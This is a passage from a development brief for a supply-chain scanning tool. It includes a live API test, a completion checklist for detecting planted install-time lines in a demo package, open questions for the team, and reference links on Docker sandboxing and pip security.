  expect(job.status).toBe('done')
  const row = (await b.listInvestigations()).find((i) => i.id === job.id)!
  expect([row.verdict, row.headline]).toEqual([job.verdict, job.report!.verdict.headline])
  expect((await b.cancelInvestigation(job.id)).status).toBe('done')
  await expect(b.getInvestigation('does-not-exist')).rejects.toMatchObject({ code: 'not_found' })
  await b.getBenchmark()
})
```

```bash
cd web && AEGIS_URL=http://localhost:8000 npx vitest run src/live.test.ts
```

This test doesn't go through a browser, so it can't catch a CORS mistake. Connect from the site once as well.

**Finished means:**

- [ ] The live test passes.
- [ ] 1.4.2 to 1.4.3 gives `BLOCK`, and names the right lines in `setup.py`.
- [ ] 1.4.1 to 1.4.2 gives `PASS`.
- [ ] With the lines removed, the package still installs and the new behaviors are gone.
- [ ] Cancel stops the containers.
- [ ] Restarting the server keeps finished reports.
- [ ] From inside a test container, nothing outside can be reached.
- [ ] Turning the AI off changes no verdict.
- [ ] Every report says what it didn't cover.

## 15. Still open: please answer these

1. Which GitHub account will own the demo repository? The site needs the exact name.
2. Will the demo run on one laptop, with the site and the server together? This brief assumes yes.
3. Is there earlier Sleeper code we should build on? There is none in this repo.
4. Is Python only fine for the deadline? This brief assumes yes.

## Sources for the container details

- [Why strace does and doesn't work in Docker](https://jvns.ca/blog/2020/04/29/why-strace-doesnt-work-in-docker/) and [the Docker change that allows it on kernel 4.8 and newer](https://github.com/moby/moby/pull/38137)
- [Docker: the none network](https://docs.docker.com/engine/network/drivers/none/) and [docker run options](https://docs.docker.com/reference/cli/docker/container/run/)
- [Recording fails in Intel images on Apple silicon](https://forums.docker.com/t/sys-ptrace-capability-for-linux-amd64/138482) (reported by users)
- [pip: secure installs](https://pip.pypa.io/en/stable/topics/secure-installs/)
- [GitHub: API rate limits](https://docs.github.com/en/rest/using-the-rest-api/rate-limits-for-the-rest-api)
